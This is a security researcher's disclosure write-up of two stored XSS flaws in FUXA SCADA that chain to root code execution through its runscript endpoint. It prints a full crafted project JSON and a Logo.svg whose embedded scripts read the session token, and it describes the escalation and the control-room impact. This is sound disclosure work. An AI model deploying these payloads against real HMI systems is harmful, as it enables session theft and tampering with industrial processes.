---
title: "When the project file is the payload: two trust-boundary risks in FUXA SCADA"
area: "OT / ICS · Web HMI/SCADA"
status: "disclosed"
year: "2026"
date: 2026-11-24
tags: fuxa, scada, ot, xss, rce, security
summary: FUXA is a capable open-source web HMI/SCADA that shows up in real OT environments. The problem is that it treats project and resource files as trusted code instead of data. Two insecure-by-design flaws let one administrator opening an untrusted project or SVG hand an attacker the admin session, and with it a path to server-side RCE and control of the process the HMI is bound to.
---

> **Advisories.** These findings were responsibly disclosed to the FUXA maintainers and tracked under GHSA-gw3j-f82r-xhgh (Critical) and GHSA-c778-833h-63pv (High). BBecause both advisories were closed as non-vulnerabilities (intended behavior), I am publishing the full technical details here so operators can evaluate the operational risk.
>
> **Scope.** Everything below was tested on my own lab instance. Every proof of concept is deliberately harmless. It reads the current session token and prints it in a local `alert`. Nothing is exfiltrated and no shell is opened. I am not publishing the weaponized escalation code.

## TL;DR

FUXA renders project and view files without sanitizing the per-widget script content. When a view renders, that stored string is compiled into a live `<script>` on `document.body` and executed. Put plainly, **a FUXA project file is executable code, not data.** Open or import a crafted project and attacker-controlled JavaScript runs inside the victim's authenticated session.

If `secureEnabled=true` and the victim is an administrator, the captured session can reach `POST /api/runscript`, which compiles arbitrary Node.js on the server. That is remote code execution. The official Docker image runs Node as root, so you land as root inside the container. If the victim is not an administrator you still walk away with a server-side request forgery primitive.

A second, independent path lands in the same place. Upload a crafted SVG resource, say a `Logo.svg`, and FUXA injects it unsanitized, so inline script in the file runs when the view loads.

Both flaws come from one root cause. **FUXA trusts the content of the files it loads.** And both need only one thing to go wrong: an administrator opening a project or resource from a source they should not have trusted. In an OT setting that single click does not end at a stolen session. It can end at the process.

## What FUXA is, and why this matters

Let me be fair to the project first. FUXA (by frangoteam) is genuinely good software. It is a full web-based HMI/SCADA platform that lets engineers build industrial dashboards by drag and drop, with no web programming, and wire them to live equipment over OPC UA, Modbus, BACnet, EtherNet/IP (Allen-Bradley), Siemens S7, WebAPI, MQTT, Beckhoff ADS, Mitsubishi MC/SLMP and Redis. The result runs in any browser, on a PC, a touch panel or a phone.

That reach is exactly why the trust model matters so much. FUXA gets deployed in operational technology environments. On the other end of the dashboard is not a web form. It is a pump, a valve, a mixer, a production line. Someone who controls a FUXA session is not defacing a page. They are sitting at the operator's own console, with the operator's own rights, looking at the same process the operator trusts.

Nothing here is a memory-corruption trick or a clever parser bug. This is a design decision. Project content is treated as trusted. That is the whole point of this write-up.

## Finding 1: Malicious project import to stored XSS to admin RCE or non-admin SSRF

GHSA-gw3j-f82r-xhgh · Assessed Critical (closed as non-vulnerability) · observed in FUXA ≤ 1.3.6

### The mechanism

A FUXA view can hold an `HtmlImage` widget that carries a `scriptContent` string. When the view renders, FUXA takes that stored string and runs it verbatim. No sanitization, no sandbox, no Content-Security-Policy:

```ts
// client/src/app/gauges/controls/html-image/html-image.component.ts  (~64–101)
const newScript = document.createElement('script');
newScript.textContent = SvgUtils.initWidget(gaugeSettings.property.scriptContent.content, ...);
document.body.appendChild(newScript);   // executes stored scriptContent
```

The render path reaches that sink through `gauges.component.ts:244`, then `HtmlImageComponent.detectChange(ga, true)`, then `initElement`. The value of `scriptContent` comes straight out of the imported project file. There is a related sink at `fuxa-view.component.ts:242`, where `innerHTML = view.svgcontent` parses event-handler markup in the view unsanitized as well.

Because all of this happens on load, just **opening or importing** a crafted project is enough. The victim does not have to click anything else.

### What the file actually looks like

A FUXA project is a JSON document. Below is a trimmed version of the PoC project, with everything that does not matter removed so the structure is readable. The important field is `property.scriptContent.content`, which is the code FUXA will run. In this PoC it only reads the session token and shows it in a local alert:

```
{
  "devices": {
    "0": {
      "id": "0",
      "name": "FUXA Server",
      "type": "FuxaServer",
      "property": {},
      "polling": 1000,
      "enabled": true,
      "tags": {}
    }
  },
  "hmi": {
    "views": [
      {
        "id": "v_b136124684-10111b",
        "name": "MainView",
        "profile": {
          "width": 1024,
          "height": 768,
          "bkcolor": "#ffffffff",
          "margin": 10,
          "align": "topCenter",
          "gridType": "fixed",
          "viewRenderDelay": 0
        },
        "items": {
          "OXC_poc0001": {
            "id": "OXC_poc0001",
            "type": "svg-ext-own_ctrl-image",
            "name": "",
            "property": {
              "events": [],
              "actions": [],
              "address": "Logo.svg",
              "type": "widget",
              "svgGuid": "poc0001",
              "svgContent": "<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"320\" height=\"200\"><text x=\"20\" y=\"105\" font-family=\"sans-serif\" font-size=\"20\">XSS PoC</text></svg>",
              "scriptContent": {
                "moduleId": "wModule_poc0001",
                "content": "var wModule_poc0001 = window.wModule_poc0001 || {};\n(function() {\n  var t = window.fuxaAccessToken\n       || (function () { try { return JSON.parse(sessionStorage.getItem('currentUser')).token; } catch (e) { return null; } })()\n       || localStorage.getItem('token')\n       || localStorage.getItem('fuxaToken')\n       || \"\";\n  alert('FUXA stored XSS PoC -> Could further be leveraged to Remote Code Execution\\u2014 token: ' + t);\n})();\nwindow.wModule_poc0001=wModule_poc0001"
              },
              "varsToBind": []
            },
            "label": "HtmlImage",
            "hide": false,
            "lock": false
          }
        },
        "variables": {},
        "svgcontent": "<svg width=\"1024\" height=\"768\" xmlns=\"http://www.w3.org/2000/svg\" xmlns:svg=\"http://www.w3.org/2000/svg\">\n <filter height=\"200\" width=\"200\" y=\"-3\" x=\"-3\" id=\"blur-filter\">\n  <feGaussianBlur stdDeviation=\"3\"/>\n </filter>\n\n <g>\n  <title>Layer 1</title>\n  <g id=\"OXC_poc0001\" type=\"svg-ext-own_ctrl-image\" transform=\"translate(40,40)\">\n   <rect x=\"0\" y=\"0\" width=\"320\" height=\"200\" fill=\"none\" stroke=\"none\"/>\n   <g id=\"D-OXC_poc0001\" type=\"widget\"></g>\n  </g>\n </g>\n</svg>",
        "type": "svg"
      }
    ],
    "layout": {
      "autoresize": false,
      "start": "v_b136124684-10111b",
      "navigation": {
        "mode": "over",
        "type": "block",
        "bkcolor": "#F4F5F7",
        "fgcolor": "#1D1D1D",
        "logo": false
      },
      "header": {
        "bkcolor": "#ffffff",
        "fgcolor": "#000000",
        "height": 46,
        "buttonHeight": 36,
        "fontSize": 13,
        "itemsAnchor": "left"
      },
      "showdev": true,
      "inputdialog": "false",
      "hidenavigation": false,
      "theme": "",
      "loginonstart": false,
      "loginoverlaycolor": "none",
      "show_connection_error": true,
      "customStyles": ""
    }
  },
  "recipes": [],
  "ar": {
    "enabled": false,
    "markers": []
  },
  "version": "1.00",
  "server": {
    "id": "0",
    "name": "FUXA Server",
    "type": "FuxaServer",
    "property": {},
    "polling": 1000
  }
}
```

A detail worth knowing, because it matters to any fix: at `project.service.ts:1268` (`cleanView`) FUXA keeps an `items` entry only if its id appears as `id="..."` inside `svgcontent`, and the item group must contain a child whose id begins with `D-OXC_`. That is why the PoC carries the matching `<g id="D-OXC_poc0001">` stub. It is a persistence rule, not a security check.

### The non-harmful proof of concept

Steps, on FUXA 1.3.6, verified from source and on the official Docker image with `secureEnabled=true`:

1. Start FUXA and log in as an administrator.
2. Open or import the PoC project.
3. The widget script runs on render and the admin's own session token appears in a local alert.

![FUXA project-import PoC: opening a crafted project runs the embedded script and surfaces the admin session token in a local alert.](assets/img/blog/fuxa-project-xss.png)

### From a stolen token to code on the server

Capturing the token is where my PoC stops. It is not where the problem stops. With `secureEnabled=true` and an administrator victim, that session can reach `POST /api/runscript` (`server/api/scripts/index.js:54`). For inline `script.test=true` code the endpoint requires an authenticated admin (lines 60 to 61), which the stolen session happily satisfies. The posted code is then compiled as a Node module with full `require` at `server/runtime/scripts/msm.js:146` (`m._compile(src, filename)`). From there, `require('child_process')` is a very short walk to command execution on the server.

I confirmed the full chain in my lab. The escalation yields a shell as **root** inside the official Docker image, on the host running the HMI. I am not publishing the weaponized escalation. The figure below only shows the resulting shell identity so the impact is on record.

![Impact confirmation for the project-import path. The captured admin session reaches POST /api/runscript and lands a root shell inside the FUXA server container](assets/img/blog/fuxa-finding1-impact.png)

If the victim is **not** an administrator, `runscript` stays out of reach. The attacker still runs JavaScript inside the FUXA origin, though, and can drive authenticated API calls on the victim's behalf. That is a server-side request forgery primitive aimed at whatever process network the server can see, which in OT is usually the most sensitive network in the building.

## Finding 2: Malicious SVG resource to persistent XSS to the same escalation

GHSA-c778-833h-63pv · Assessed High (closed as non-vulnerability) · observed in FUXA ≤ 1.3.6

This one does not even need a whole project. FUXA lets you upload image resources, SVGs among them, like a logo or an icon. An SVG is not a flat picture. It is XML, and XML can carry script. FUXA stores the file and later injects it into the view without sanitizing it, so inline script in the SVG runs when the view loads.

The result is a **persistent** cross-site scripting. Once the malicious `Logo.svg` sits in the project's resources, every operator who opens a view that uses it runs the attacker's code in their own authenticated session. That is the dangerous part for an OT control room. A logo is the kind of asset that gets shared, reused across projects and copied between sites without a second thought, and it fires for every viewer, not just the person who imported it. The harmless PoC is the same idea as before. The embedded script reads the session token and shows it locally:

### The crafted file

Here is the `Logo.svg` from the proof of concept, exactly as used. The base64 blob is only a placeholder image so the file passes as an ordinary logo. The `CDATA` script is the active part, and it does nothing more than read the session token and show it in a local alert:

```
cat << 'EOF' > Logo.svg
<svg xmlns="http://www.w3.org/2000/svg" width="320" height="200">
  <!-- Hardcoded Base64 Logo just to makes it look as real logo -->
<image href="data:image/png;base64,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" x="0" y="0" width="320" height="200" />
  <script type="text/javascript">
  <![CDATA[
    var wModule_poc0001 = window.wModule_poc0001 || {};
    (function () {
      var t = window.fuxaAccessToken
           || (function () { try { return JSON.parse(sessionStorage.getItem('currentUser')).token; } catch (e) { return null; } })()
           || localStorage.getItem('token')
           || localStorage.getItem('fuxaToken')
           || "";
      alert('FUXA stored XSS PoC -> Could further be leveraged to Remote Code Execution \u2014 token: ' + t);
    })();
    window.wModule_poc0001 = wModule_poc0001;
  ]]>
</script>
</svg>
EOF
```

![FUXA SVG-resource PoC: a crafted Logo.svg executes on view load and surfaces the session token.](assets/img/blog/fuxa-svg-xss.png)

From a captured admin session, the escalation to `runscript` and server-side code execution is identical to previous finding. These are two independent front doors into the same room.

![Impact confirmation for the SVG-resource path. The same escalation lands a root shell inside the FUXA server container, with whoami, id, hostname and pwd shown, the crafted widget on the FUXA canvas and the listener capturing the session token. The internal IP address is redacted.](assets/img/blog/fuxa-finding2-impact.png)

## OT impact: what this actually means on a production site

In IT, "stored XSS leading to RCE" is already a bad day. In OT the consequences land in the physical world, so it is worth being concrete about what an attacker can do once they hold a FUXA session or code execution on the server. The point is not to be alarmist. It is that the blast radius of one bad project import is the process itself.

**Manipulate the HMI the operator trusts.** With control of the session, the attacker can change what the operator sees and what the operator sends. Setpoints, commands, writable tags and control buttons on the dashboard are all reachable through the same authenticated API the real operator uses. A valve shown as closed can be opened. A setpoint shown as safe can be driven somewhere unsafe.

**Send commands to PLCs and field devices.** FUXA talks to the plant over Modbus, OPC UA, Siemens S7, EtherNet/IP, BACnet, Beckhoff ADS, Mitsubishi MC/SLMP and more. Those connections are configured in the project and run with the server's access. Code on the FUXA server, or a driven session, can write to the devices FUXA already reaches, with FUXA's own credentials and network position. This is the step that turns a web bug into a process-control problem.

**Lie to the operator.** The same unsanitized rendering that makes the attack possible also lets the attacker forge the display. Values can be frozen or spoofed so the dashboard shows a normal, healthy process while the real one is being pushed out of bounds. This is the classic ICS pattern of hiding the attack from the people watching the screens.

**Suppress or mask alarms.** FUXA manages alarms and historical data. An attacker who controls the server or an admin session can disable, re-threshold or hide alarms, so the one safety net that should fire during an abnormal condition stays quiet. Falsifying history also frustrates the post-incident investigation.

**Pivot deeper into the OT network.** A FUXA server is well placed. It already routes to the field devices and often to engineering workstations and historians. Code execution there is a foothold on the control network, not just on one host, and the SSRF path gives even a non-admin a way to reach internal services the browser could not touch directly.

**Persist.** Because the malicious logic lives inside project and resource files, it survives in the most natural way possible: in the backup. Restore the project, re-import it at another site, copy the shared `Logo.svg`, and the payload comes back. Nothing about it looks like malware. It looks like a project file.

**Cause real disruption.** Chain the above and you reach process disruption, equipment damage, product loss, downtime and, depending on what the process is, a safety impact. On a site without independent, hardwired safety systems, the HMI layer is a lot closer to the physical process than anyone is comfortable admitting.

None of this requires a second vulnerability. It is the designed capability of an HMI, used by whoever holds the session.

## The disclosure, and the maintainer's response

I reported both issues to the FUXA maintainers. They reviewed them and closed both reports as *not a vulnerability*. I want to represent their position fairly, because it is considered and worth engaging with. The wording below is my own summary of their reasoning, not a direct quotation:

>*The summary below reflects my understanding of their reasoning (paraphrased, not a verbatim quotation):*
>
>
>- Custom widgets in FUXA are designed to run JavaScript so developers can build flexible SCADA/HMI applications.
>
>- Only administrators can import projects or add custom widgets. Because FUXA project files act as application configurations rather than plain data, they can include executable code.
>
>- Administrators must only import projects and widgets from trusted sources.
>
>- Because this behavior is intentional and does not bypass existing authorization controls, the reports were closed as not a vulnerability.

That is a legitimate product decision, and the authorization point is correct. Nothing here defeats FUXA's login. I am documenting this anyway, not to argue that the behaviour is unintended, but because *intended* and *safe by design* are two different things. In OT that difference carries real weight.

One more detail worth stating. FUXA defaults to `secureEnabled=false`, which means authentication is off out of the box. Version 1.3.6 adds a startup notification about it, and that is a real improvement. Turning authentication on does not remove the risk, though. With `secureEnabled=true` the admin case actually gets stronger, because an authenticated admin session is precisely what `runscript` trusts.

### Why I still consider this insecure by design

"Only import from trusted sources" is good advice. It is not a security control. It is a request that a human never make a mistake. It asks every administrator to never import a shared project, never accept a template, never open a file from a vendor, an integrator or a colleague, for the entire life of the deployment. Defense-in-depth and security-by-design exist because that assumption does not survive contact with the real world. One import, once, by one admin, is all it takes. If that FUXA server sits on a flat network or faces the internet, that single click turns into code execution on the plant floor.

Calling a project file "configuration that may contain code" also quietly moves a heavy burden onto the operator. In practice it means a `.json` someone emailed you is an executable you are being asked to run with production privileges. Most operators do not read a SCADA project file as source before opening it, and nothing in the workflow tells them they should.

A design that stayed closer to security-by-design could keep the feature and still be safer. Treat stored project and resource content as untrusted data by default. Sanitize SVG on upload and again on render. Apply a restrictive Content-Security-Policy. Put any code-executing widget behind an explicit, per-project, opt-in trust boundary with a clear warning, instead of running it silently on load. The goal is not to take away the flexibility the maintainers value. The goal is to make *executing code* a deliberate choice rather than a side effect of opening a file.

Reasonable people can disagree about where that line belongs, and I respect the maintainers' call on their own project. I am documenting it here so that operators running FUXA in OT can make that risk decision with their eyes open.

## Where defense actually has to start

Even with better handling inside FUXA, the first line of defense for a system like this is not in the application at all. It is the network and the architecture around it.

- **Segment the OT network.** An HMI/SCADA server belongs on an isolated, monitored segment, reachable only from the operator stations and systems that truly need it, along the lines of IEC 62443 zones and conduits. The blast radius of a captured HMI session should be small by design.
- **Do not expose it to the internet.** A FUXA instance reachable from the public internet is a finding on its own, before any of these bugs come into play. Keep it strictly off the public perimeter.
- **Enforce privileged remote access.** When off-site engineering or vendor support is unavoidable, route it through a dedicated jump host or bastion with MFA, session recording, and just-in-time approval—never an open VPN tunnel straight into the control layer.
- **Apply least privilege to the runtime.** Running the server as root, which the stock Docker image does, turns "code execution in a container" into "root in a container." Drop privileges and constrain the container.
- **Protect the link to the field.** Independent, hardwired safety systems and sane device-level limits mean the HMI layer is not the only thing standing between a bad command and a bad outcome.
- **Then** harden the application. Keep authentication on, restrict `allowedOrigins`, and only ever load projects and resources whose provenance you can actually vouch for.

The bugs are the application's to fix. In an OT setting, though, the architecture around the application is what decides whether a single bad click is an inconvenience or an incident.

